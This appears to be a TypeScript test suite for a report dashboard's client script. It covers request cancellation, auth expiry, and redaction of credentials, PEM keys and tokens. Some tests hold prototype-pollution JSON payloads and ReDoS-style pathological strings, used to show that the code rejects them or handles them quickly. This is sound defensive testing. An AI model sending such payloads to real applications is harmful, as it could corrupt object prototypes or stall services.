      { clipboardMode: "reject" },
    );
    await rejectVm.reportUi.loadReport();
    expect(await rejectVm.reportUi.copyMarkdown()).toBe(false);
    expect(rejectVm.getEl("report-action-out").textContent).toContain("Clipboard write blocked");

    // Missing clipboard + missing Blob/URL in minimal node:vm never throws
    const minimalVm = createReportVm(
      async (input) =>
        String(input).includes("format=markdown")
          ? okMarkdown(SAMPLE_MARKDOWN)
          : okJson(SAMPLE_REPORT),
      { clipboardMode: "missing", omitBlobAndUrl: true, omitSetTimeout: true },
    );
    await minimalVm.reportUi.loadReport();
    expect(await minimalVm.reportUi.copyMarkdown()).toBe(false);
    expect(minimalVm.getEl("report-action-out").textContent).toContain("Clipboard API unavailable");
    expect(await minimalVm.reportUi.downloadMarkdown()).toBe(false);
    expect(minimalVm.getEl("report-action-out").textContent).toContain(
      "Blob download is unavailable",
    );
    expect(minimalVm.reportUi.downloadJson()).toBe(false);
    expect(minimalVm.getEl("report-action-out").textContent).toContain(
      "Blob download is unavailable",
    );
  });

  it("cancels stale in-flight requests via AbortController & sequence guards, handles HTTP 401, and resets cleanly via clearReportView()", async () => {
    const heldResolvers: Array<{
      url: string;
      signal: AbortSignal | undefined;
      resolve: (v: unknown) => void;
    }> = [];
    let holdRequests = true;

    const vmHarness = createReportVm(async (input, init) => {
      const url = String(input);
      if (holdRequests) {
        return new Promise((resolve) => {
          heldResolvers.push({ url, signal: init?.signal, resolve });
        });
      }
      if (url.includes("format=markdown")) {
        return okMarkdown("# Headrace Executive Report\n- **Window:** Last 90 days");
      }
      return okJson({
        ...SAMPLE_REPORT,
        days: 90,
        executiveSummary: { ...SAMPLE_REPORT.executiveSummary, headline: "Fresh 90d Report" },
      });
    });

    // 1. Start slow 7d request, then supersede with fast 90d request
    const slowP = vmHarness.reportUi.loadReport(7);
    expect(heldResolvers).toHaveLength(2);
    const slowSignals = heldResolvers.map((h) => h.signal);

    holdRequests = false;
    const fastRes = await vmHarness.reportUi.loadReport(90);
    expect(fastRes?.days).toBe(90);
    expect(slowSignals.every((s) => s?.aborted === true)).toBe(true);
    expect(collectText(vmHarness.getEl("report-meta-strip"))).toContain("Fresh 90d Report");

    // Late resolution of superseded 7d request must NOT overwrite 90d DOM
    heldResolvers[0]?.resolve(
      okJson({
        ...SAMPLE_REPORT,
        days: 7,
        executiveSummary: { ...SAMPLE_REPORT.executiveSummary, headline: "STALE 7D REPORT" },
      }),
    );
    heldResolvers[1]?.resolve(okMarkdown("# STALE 7D MARKDOWN"));
    expect(await slowP).toBeNull();
    expect(collectText(vmHarness.getEl("report-meta-strip"))).toContain("Fresh 90d Report");
    expect(collectText(vmHarness.getEl("report-meta-strip"))).not.toContain("STALE 7D");
    expect(vmHarness.getEl("report-markdown-preview").textContent).toContain("Last 90 days");

    // 2. Trigger download to create a pending Blob revoke, then call clearReportView()
    expect(vmHarness.reportUi.downloadJson()).toBe(true);
    expect(vmHarness.revokedUrls).toHaveLength(0);
    vmHarness.reportUi.clearReportView();
    expect(vmHarness.revokedUrls).toEqual(["blob:headrace-report-1"]);
    expect(vmHarness.getEl("report-meta-strip").children).toHaveLength(0);
    expect(vmHarness.getEl("report-kpis").children).toHaveLength(0);
    expect(vmHarness.getEl("report-recommendations-wrap").children).toHaveLength(0);
    expect(vmHarness.getEl("report-markdown-preview").textContent).toBe("");
    expect(vmHarness.getEl("report-days-select").value).toBe("30");
    expect(vmHarness.getEl("report-status-badge").textContent).toBe("locked");
    expect(vmHarness.getEl("report-copy-md-btn").disabled).toBe(true);
    expect(vmHarness.getEl("report-download-md-btn").disabled).toBe(true);
    expect(vmHarness.getEl("report-download-json-btn").disabled).toBe(true);
    expect(await vmHarness.reportUi.copyMarkdown()).toBe(false);
    expect(await vmHarness.reportUi.downloadMarkdown()).toBe(false);
    expect(vmHarness.reportUi.downloadJson()).toBe(false);

    // 3. Sequence guard alone works without AbortController + host sessionSeq bump rejects late responses
    const noAbortHeld: Array<(v: unknown) => void> = [];
    const noAbortVm = createReportVm(
      async () =>
        new Promise((resolve) => {
          noAbortHeld.push(resolve);
        }),
      { omitAbortController: true },
    );
    const pSess = noAbortVm.reportUi.loadReport(30);
    noAbortVm.bumpSessionSeq();
    for (const r of noAbortHeld) r(okJson(SAMPLE_REPORT));
    expect(await pSess).toBeNull();
    expect(noAbortVm.getEl("report-kpis").children).toHaveLength(0);

    // 4. HTTP 401 triggers handleAuthExpired once & clears view
    const authVm = createReportVm(async () => okJson({ error: "Unauthorized" }, 401));
    expect(await authVm.reportUi.loadReport()).toBeNull();
    expect(authVm.authExpiredCalls).toHaveLength(1);
    expect(authVm.getEl("report-status-badge").textContent).toBe("locked");
    expect(authVm.getEl("report-kpis").children).toHaveLength(0);
  });

  it("rejects incoming JSON with __proto__, constructor, or prototype keys without polluting prototypes or rendering poisoned data", async () => {
    const poisonedPayloads = [
      '{"__proto__":{"polluted":true},"schemaVersion":1,"executiveSummary":{"headline":"MUST-NOT-RENDER"}}',
      '{"schemaVersion":1,"executiveSummary":{"constructor":{"prototype":{"polluted":true}},"headline":"MUST-NOT-RENDER"}}',
      '{"schemaVersion":1,"executiveSummary":{"headline":"ok"},"recommendations":[{"prototype":{"polluted":true},"title":"MUST-NOT-RENDER"}]}',
    ];

    for (const rawJson of poisonedPayloads) {
      const parsed = JSON.parse(rawJson);
      const vmHarness = createReportVm(async (input) => {
        if (String(input).includes("format=markdown")) return okMarkdown(SAMPLE_MARKDOWN);
        return okJson(parsed);
      });

      const res = await vmHarness.reportUi.loadReport();
      expect(res).toBeNull();
      expect(vmHarness.getEl("report-status-badge").textContent).toBe("invalid response");
      expect(vmHarness.getEl("report-action-out").textContent).toContain("prototype key");
      expect(collectText(vmHarness.getEl("report-meta-strip"))).not.toContain("MUST-NOT-RENDER");
      expect(collectText(vmHarness.getEl("report-recommendations-wrap"))).not.toContain(
        "MUST-NOT-RENDER",
      );
      expect(vmHarness.getEl("report-kpis").children).toHaveLength(0);
      expect(vmHarness.reportUi.renderReport(parsed)).toBe(false);
    }

    expect((Object.prototype as Record<string, unknown>).polluted).toBeUndefined();
  });

  it("executes client-side O(N) scrubber on pathological inputs in < 100ms using linear email regex and backward while loops", async () => {
    const js = renderReportScriptJs();
    expect(js).toContain(
      "/(?<![A-Za-z0-9._%+-])[A-Za-z0-9._%+-]+@(?:[A-Za-z0-9-]+\\.)+[A-Za-z]{2,}/g",
    );
    expect(js).toContain("while (coreEnd > 0)");
    expect(js).toContain("while (end > 0)");

    let currentError = "";
    const vmHarness = createReportVm(async () => okJson({ error: currentError }, 400));

    const pathologicalInputs = [
      "a".repeat(32_000),
      "z".repeat(32_000),
      `a@${"a.".repeat(16_000)}1`,
      `https://example.com/${".".repeat(32_000)}`,
      `${" ".repeat(32_000)}trailing`,
    ];

    for (const payload of pathologicalInputs) {
      currentError = payload;
      const t0 = performance.now();
      await vmHarness.reportUi.loadReport();
      const elapsedMs = performance.now() - t0;
      expect(elapsedMs).toBeLessThan(100);
    }

    // Standard email redaction still works cleanly
    currentError = `Contact ${["ops.alerts", "sub.example.com"].join("@")} now.`;
    await vmHarness.reportUi.loadReport();
    expect(vmHarness.getEl("report-action-out").textContent).toBe(
      "Report generation failed: Contact [redacted-email] now.",
    );

    // Pathological multiline Markdown input also scrubs in < 100ms
    const mdReDosPayload = [
      "# Report",
      `a@${"a.".repeat(16_000)}1${" ".repeat(16_000)}`,
      `https://example.com/${".".repeat(16_000)}`,
    ].join("\n");
    const mdVm = createReportVm(async (input) =>
      String(input).includes("format=markdown")
        ? okMarkdown(mdReDosPayload)
        : okJson(SAMPLE_REPORT),
    );
    const tMd = performance.now();
    await mdVm.reportUi.loadReport();
    expect(performance.now() - tMd).toBeLessThan(100);
  });

  it("handles fallback fetch without fetchJsonSafe, partial Markdown 500, Markdown-only 401, immediate revokeObjectURL without setTimeout, button clicks, and all health/empty states", async () => {
    // 1. Fallback fetch (no fetchJsonSafe), partial Markdown 500, and immediate revokeObjectURL without setTimeout
    const fallbackVm = createReportVm(
      async (input) => {
        const url = String(input);
        if (url.includes("format=markdown")) {
          return okJson({ error: "Markdown renderer busy" }, 500);
        }
        return okJson({
          ...SAMPLE_REPORT,
          executiveSummary: {
            ...SAMPLE_REPORT.executiveSummary,
            overallHealth: "action_required",
            resilienceScore: 42,
            resilienceGrade: "F",
          },
          recommendations: [],
        });
      },
      { useFetchJsonSafe: false, omitSetTimeout: true },
    );

    // Trigger via #report-generate-btn click listener
    fallbackVm.getEl("report-generate-btn").click();
    await new Promise((r) => setTimeout(r, 15));

    expect(fallbackVm.getEl("report-status-badge").textContent).toBe("action required");
    expect(fallbackVm.getEl("report-status-badge").className).toBe("badge throttled");
    expect(collectText(fallbackVm.getEl("report-kpis"))).toContain("Grade F (42.0/100)");
    expect(collectText(fallbackVm.getEl("report-recommendations-wrap"))).toContain(
      "No prioritized recommendations",
    );
    expect(fallbackVm.getEl("report-markdown-preview").textContent).toContain(
      "Markdown preview unavailable",
    );

    // Trigger JSON download via #report-download-json-btn click listener; without setTimeout, revokeObjectURL fires immediately
    fallbackVm.getEl("report-download-json-btn").click();
    expect(fallbackVm.createdBlobs).toHaveLength(1);
    expect(fallbackVm.revokedUrls).toEqual(["blob:headrace-report-1"]);

    // 2. HTTP 401 on Markdown fetch only triggers handleAuthExpired once & locks view
    const md401Vm = createReportVm(async (input) => {
      if (String(input).includes("format=markdown")) {
        return okJson({ error: "Unauthorized" }, 401);
      }
      return okJson(SAMPLE_REPORT);
    });
    expect(await md401Vm.reportUi.loadReport()).toBeNull();
    expect(md401Vm.authExpiredCalls).toHaveLength(1);
    expect(md401Vm.getEl("report-status-badge").textContent).toBe("locked");
  });

  it("scrubs before truncating non-JSON errors/Markdown, redacts unclosed PEM bodies in O(N), and preserves error status on failed on-demand Markdown", async () => {
    const pemHeader = `${"-----"}BEGIN PRIVATE KEY${"-----"}`;
    const bodyFrag = ["MIIEvQIBADAN", "BgkqhkiG9w0B", "AQEFAASCBKcw"].join("");
    const splitEmail = `${"x".repeat(235)}alice@corp.example.com`;
    const errVm = createReportVm(async (input) => {
      if (String(input).includes("format=markdown")) {
        return {
          ok: false,
          status: 500,
          text: async () => splitEmail,
          json: async () => {
            throw new SyntaxError("not json");
          },
        };
      }
      return okJson(SAMPLE_REPORT);
    });
    await errVm.reportUi.loadReport();
    const errBanner = errVm.getEl("report-action-out").textContent;
    expect(errBanner).not.toContain("alice@");
    expect(errBanner).not.toContain("corp.example.com");

    // Clicking Copy Markdown when on-demand fetch fails keeps the error status instead of claiming no report exists
    await errVm.reportUi.copyMarkdown();
    expect(errVm.getEl("report-action-out").textContent).not.toContain("Generate a report first");

    // Unclosed PEM & repeated BEGIN markers scrub in linear O(N) without leaking base64 key body
    const advMd = `# Report\n${pemHeader.repeat(5000)}\nKey: ${pemHeader}\n${bodyFrag}`;
    const pemVm = createReportVm(async (input) =>
      String(input).includes("format=markdown") ? okMarkdown(advMd) : okJson(SAMPLE_REPORT),
    );
    const t0 = performance.now();
    await pemVm.reportUi.loadReport();
    expect(performance.now() - t0).toBeLessThan(500);
    const preview = pemVm.getEl("report-markdown-preview").textContent;
    expect(preview).toContain("[REDACTED]");
    expect(preview).not.toContain(bodyFrag);
  });

  it("redacts IPv6 bracketed webhook/credentialed URLs and non-HTTP credentialed URIs in linear O(N) time", async () => {
    const ipv6Webhook =
      "http://[::1]:7842/api/webhooks/slack-secret-123456?token=my_super_secret_val";
    const ipv6Cred = "http://user:pass@[::1]:7842/secret?token=abc123456";
    const wrappedIpv6 = "[http://[::1]:7842/admin?token=wrapped_secret_99]";
    const pgUri = "postgres://admin:SuperSecretPass@127.0.0.1:5432/prod";
    const redisUri = "redis://:RedisPass99@127.0.0.1:6379/0";
    const mongoUri = "mongodb+srv://dbuser:DbSecret@cluster.internal/app";
    const mysqlUri = "mysql://root:RootPw123@127.0.0.1:3306/main";
    const amqpUri = "amqps://guest:AmqpPw@broker.internal:5671/vhost";
    const wssUri = "wss://streamTok@stream.internal/events";

    const sensitiveMd = [
      "# Security Check",
      `Webhook: ${ipv6Webhook}`,
      `Cred: ${ipv6Cred}`,
      `Wrapped: ${wrappedIpv6}`,
      `DB: ${pgUri}`,
      `Cache: ${redisUri}`,
      `Mongo: ${mongoUri}`,
      `MySQL: ${mysqlUri}`,
      `AMQP: ${amqpUri}`,
      `WS: ${wssUri}`,
      `Flood: http://[::1]${"]".repeat(20_000)}`,
    ].join("\n");

    const vmHarness = createReportVm(async (input) =>
      String(input).includes("format=markdown") ? okMarkdown(sensitiveMd) : okJson(SAMPLE_REPORT),
    );
    const t0 = performance.now();
    await vmHarness.reportUi.loadReport();
    expect(performance.now() - t0).toBeLessThan(200);

    const preview = vmHarness.getEl("report-markdown-preview").textContent;
    expect(preview).toContain("Webhook: [REDACTED_WEBHOOK_URL]");
    expect(preview).toContain("Cred: [REDACTED_URL]");
    expect(preview).toContain("Wrapped: [[REDACTED_URL]]");
    expect(preview).toContain("DB: postgres://[REDACTED]@127.0.0.1:5432/prod");
    expect(preview).toContain("Cache: redis://[REDACTED]@127.0.0.1:6379/0");
    expect(preview).toContain("Mongo: mongodb+srv://[REDACTED]@cluster.internal/app");
    expect(preview).toContain("MySQL: mysql://[REDACTED]@127.0.0.1:3306/main");
    expect(preview).toContain("AMQP: amqps://[REDACTED]@broker.internal:5671/vhost");
    expect(preview).toContain("WS: wss://[REDACTED]@stream.internal/events");

    for (const secret of [
      "slack-secret-123456",
      "my_super_secret_val",
      "user:pass",
      "abc123456",
      "wrapped_secret_99",
      "SuperSecretPass",
      "RedisPass99",
      "DbSecret",
      "RootPw123",
      "AmqpPw",
      "streamTok",
    ]) {
      expect(preview).not.toContain(secret);
    }
  });

  it("redacts comma/semicolon URLs, fragment tokens, prefixed/hyphenated secret query params, and Authorization Basic/Digest/Token headers in O(N) time", async () => {
    const basicCred = ["dXNl", "cjpw", "YXNz", "MTIz"].join("");
    const mdLines = [
      "# Scrubber Round-2 Verification",
      "CommaURL: https://api.example.com/v1/items/a,b;c?token=commaSecret99, trailing",
      "SemiURL: https://api.example.com/path;jsessionid=xyz?x-api-key=semiSecret88; trailing",
      "CleanComma: https://docs.example.com/v1/a,b;c,",
      "FragAccess: https://app.example.com/cb#access_token=fragAccessTok99",
      "FragId: https://app.example.com/cb#id_token=fragIdTok88",
      "FragRefresh: https://app.example.com/cb#refresh-token=fragRefreshTok77",
      "PrefixedQuery: https://api.example.com/v1?x_api_key=xApiKeyVal66",
      "ClientSecret: https://api.example.com/v1?foo=1&client-secret=cliSec55",
      "WebhookSecret: https://api.example.com/v1?webhook-secret=whSec44",
      "PrivateKey: https://api.example.com/v1?private_key=privKey33",
      "SessionTok: https://api.example.com/v1?session_token=sessTok22",
      "OauthTok: https://api.example.com/v1?oauth_token=oauthTok11",
      "BenignFrag: https://docs.example.com/guide?page=2#overview",
      `AuthBasic: Authorization: Basic ${basicCred}`,
      `ProxyBasic: Proxy-Authorization: Basic ${basicCred}`,
      "AuthDigest: authorization: Digest digestSecret99",
      "AuthToken: Authorization: Token myTokenVal99",
      `AdvAuth: Proxy-Authorization: Basic ${" ".repeat(15_000)}ab`,
      `AdvUrl: https://example.com/${",".repeat(10_000)}?x-api-key=advKey`,
    ].join("\n");

    const vmHarness = createReportVm(async (input) =>
      String(input).includes("format=markdown") ? okMarkdown(mdLines) : okJson(SAMPLE_REPORT),
    );
    const t0 = performance.now();
    await vmHarness.reportUi.loadReport();
    expect(performance.now() - t0).toBeLessThan(200);

    const preview = vmHarness.getEl("report-markdown-preview").textContent;
    expect(preview).toContain("CommaURL: [REDACTED_URL], trailing");
    expect(preview).toContain("SemiURL: [REDACTED_URL]; trailing");
    expect(preview).toContain("CleanComma: https://docs.example.com/v1/a,b;c,");
    expect(preview).toContain("FragAccess: [REDACTED_URL]");
    expect(preview).toContain("FragId: [REDACTED_URL]");
    expect(preview).toContain("FragRefresh: [REDACTED_URL]");
    expect(preview).toContain("PrefixedQuery: [REDACTED_URL]");
    expect(preview).toContain("ClientSecret: [REDACTED_URL]");
    expect(preview).toContain("WebhookSecret: [REDACTED_WEBHOOK_URL]");
    expect(preview).toContain("PrivateKey: [REDACTED_URL]");
    expect(preview).toContain("SessionTok: [REDACTED_URL]");
    expect(preview).toContain("OauthTok: [REDACTED_URL]");
    expect(preview).toContain("BenignFrag: https://docs.example.com/guide?page=2#overview");
    expect(preview).toContain("AuthBasic: Authorization: Basic [REDACTED]");
    expect(preview).toContain("ProxyBasic: Proxy-Authorization: Basic [REDACTED]");
    expect(preview).toContain("AuthDigest: authorization: Digest [REDACTED]");
    expect(preview).toContain("AuthToken: Authorization: Token [REDACTED]");
    expect(preview).toContain("AdvUrl: [REDACTED_URL]");

    for (const leaked of [
      "commaSecret99",
      "semiSecret88",
      "fragAccessTok99",
      "fragIdTok88",
      "fragRefreshTok77",
      "xApiKeyVal66",
      "cliSec55",
      "whSec44",
      "privKey33",
      "sessTok22",
      "oauthTok11",
      basicCred,
      "digestSecret99",
      "myTokenVal99",
      "advKey",
    ]) {
      expect(preview).not.toContain(leaked);
    }
  });
});
